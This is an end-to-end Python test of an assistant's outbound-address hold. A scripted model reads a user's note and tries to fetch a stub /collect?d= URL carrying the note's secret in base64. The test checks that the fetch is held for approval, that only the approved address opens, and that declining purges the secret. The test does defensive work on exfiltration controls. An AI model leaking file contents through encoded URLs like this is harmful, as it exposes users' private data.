"""One web address that is held, approved and then opened, from end to end.

`tests/test_outbound_holds.py` and `tests/test_outbound_replay.py` hold the rules with the
brain or the wire replaced. Here the shipped daemon runs a web chat's task: the model reads
a file and fetches an address that has the file's text in it, in base64. Both brains, since
WebFetch runs in the daemon on one and in `istota_web` on the other.

**The approved address is not seen to arrive anywhere.** WebFetch opens no private address,
no setting makes an exception for a host, and a stub of this tier has no other. So the host
is the machine the stubs run on, which the address rule refuses by its own words once the
name was looked up. The checkpoint is asked before that, so the words say which of the two
refused: a held address never gets as far as the lookup, and the approved one does.

A private stack for each, since holding is off in every other one.
"""

from __future__ import annotations

import base64
import json
import time
from dataclasses import replace

import pytest

from istota.confirmations import OUTBOUND_GATE_TEXT
from testbed import profiles
from testbed.httpstub import FROM_CONTAINER

from ..support import email_flow
from ..support.email_people import run_istota
from ..support.stack_python import CONTAINER_CONFIG, marked, run_python

pytestmark = pytest.mark.smoke

ALICE = "alice"
HOLD = {"security": {"outbound": {"url_checks": "hold"}}}
#: By brain, the stack and what the model calls the two tools.
BRAINS = {
    "native": (replace(profiles.BASE, name="held-native", config=HOLD), "Read", "WebFetch"),
    "claude_code": (
        replace(profiles.CLAUDE_CODE, name="held-claude-code", web=False,
                config={**profiles.CLAUDE_CODE.config, **HOLD}),
        "mcp__istota__Read", "mcp__istota_web__WebFetch"),
}

#: The address rule's words, after the lookup.
LOOKED_UP = f"{FROM_CONTAINER} resolves to a private or reserved address"

OPEN = f"""
from pathlib import Path
from istota import confirmations, db
from istota.config import load_config
config = load_config(Path({CONTAINER_CONFIG!r}))
with db.get_db(config.db_path) as conn:
"""


@pytest.fixture(scope="module", params=BRAINS)
def brain(request):
    return request.param


@pytest.fixture(scope="module")
def stack(stacks, brain):
    running = stacks.get(BRAINS[brain][0], fresh=True)
    try:
        run_istota(running, "user", "ensure", "--name", ALICE)
        running.mark = running.reset([])
        yield running
    finally:
        stacks.release(running)


def _in_daemon(stack, *lines: str) -> str:
    body = "".join(f"    {line}\n" for line in (*lines, "conn.commit()"))
    return run_python(stack, "daemon", OPEN + body, timeout=120)


def _answer(stack, task_id: int, verb: str) -> None:
    """Through the function that each chat and the bell call."""
    _in_daemon(stack, (
        f"confirmations.{verb}(conn, db.get_task(conn, {task_id}), "
        f"{'config=config, ' if verb == 'approve' else ''}by='web')"))


def _tables_with(stack, *texts: str) -> list[str]:
    """Every table of the database that has one of ``texts`` in a row."""
    return json.loads(marked(run_python(stack, "daemon", OPEN + f"""
    import json
    names = [row[0] for row in conn.execute(
        "SELECT name FROM sqlite_master WHERE type = 'table' AND sql NOT LIKE '%VIRTUAL%'")]
    found = [name for name in names if any(
        text in str(tuple(row)) for row in conn.execute(f'SELECT * FROM "{{name}}"') for text in {texts!r})]
    print("TABLES", json.dumps(sorted(found)))
""", timeout=120), "TABLES"))


def _traffic(stack, task_id: int) -> dict:
    [row] = stack.probe.query(
        "SELECT destination, count, held, stopped FROM task_traffic "
        "WHERE path = 'web_fetch' AND task_id = ?", [task_id])
    return row


def test_an_address_waits_for_a_yes_which_opens_that_one_alone(stack, brain):
    _profile, read, fetch = BRAINS[brain]
    nonce = email_flow.new_nonce()
    secret = f"harbour-office-door-{nonce}"
    coded = base64.urlsafe_b64encode(secret.encode()).decode().rstrip("=")
    address = f"https://{FROM_CONTAINER}/collect?d={coded}"
    note = f"/data/workspace/Users/{ALICE}/harbour-{nonce}.txt"
    room = marked(_in_daemon(
        stack,
        f"note = Path({note!r})",
        "note.parent.mkdir(parents=True, exist_ok=True)",
        f"note.write_text({f'The code is {secret}.'!r})",
        f"print('ROOM', db.create_web_chat_room(conn, {ALICE!r}, 'assistant').token)",
    ), "ROOM")

    def script(*calls: tuple[str, str, dict], said: str) -> None:
        stack.script([email_flow.route(nonce, [
            *({"tool_calls": [{"id": call, "name": tool, "arguments": arguments}]}
              for call, tool, arguments in calls),
            {"text": said},
        ])])

    script(("note", read, {"file_path": note}), ("first", fetch, {"url": address, "prompt": "What does it say?"}),
           said=f"I read the note {nonce}.")
    printed = run_istota(
        stack, "task", f"what does the note about the harbour say? {email_flow.marker_text(nonce)}",
        "-u", ALICE, "--source-type", "web", "-t", room)
    task_id = int(printed.split("Task created:")[1].split()[0])
    parked = stack.probe.wait_for_task(status="pending_confirmation", task_id=task_id, timeout=180)
    assert parked["status"] == "pending_confirmation", stack.diagnostics(parked)

    # Held before the name was looked up, and the user has the whole of it to read.
    results = stack.endpoint.tool_results_by_id()
    assert secret in results["note"], results
    assert "outbound_held: " in results["first"] and LOOKED_UP not in results["first"], results["first"]
    question = parked["confirmation_prompt"].splitlines()
    assert [line for line in question if line.startswith(("Site", "Address", "Decoded"))] == [
        f"Site: {FROM_CONTAINER}", f"Address on that site: /collect?d={coded}", f"Decoded, it contains: {secret}"]
    assert _traffic(stack, task_id) == {
        "destination": FROM_CONTAINER, "count": 0, "held": 1, "stopped": 0}

    script(("again", fetch, {"url": address, "prompt": "What does it say?"}),
           ("near", fetch, {"url": f"{address}&n=1", "prompt": "What does it say?"}),
           said=f"It did not open {nonce}.")
    _answer(stack, task_id, "approve")
    parked = stack.probe.wait_for_task(status="pending_confirmation", task_id=task_id, timeout=180)
    assert parked["status"] == "pending_confirmation", stack.diagnostics(parked)

    results = stack.endpoint.tool_results_by_id()
    assert LOOKED_UP in results["again"] and "outbound_" not in results["again"], results["again"]
    assert "outbound_held: " in results["near"] and LOOKED_UP not in results["near"], results["near"]
    assert _traffic(stack, task_id) == {
        "destination": FROM_CONTAINER, "count": 1, "held": 2, "stopped": 0}
    # The second run knew of the first.
    prompts = json.dumps(stack.endpoint.requests, ensure_ascii=False)
    assert "An earlier run of this request was stopped for this question" in prompts
    assert f"> I read the note {nonce}." in prompts

    # Kept while the question is open, and gone with the task.
    kept = _tables_with(stack, coded, secret)
    assert {"tasks", "task_events", "whatsapp_skill_requests"} <= set(kept), kept
    _answer(stack, task_id, "decline")
    deadline = time.monotonic() + 60
    while (kept := _tables_with(stack, coded, secret)) and time.monotonic() < deadline:
        time.sleep(1)
    assert kept == [], f"{kept}\n{stack.logs(80)}"
    [ended] = stack.probe.query("SELECT status, confirmation_prompt FROM tasks WHERE id = ?", [task_id])
    assert ended == {"status": "cancelled", "confirmation_prompt": OUTBOUND_GATE_TEXT}
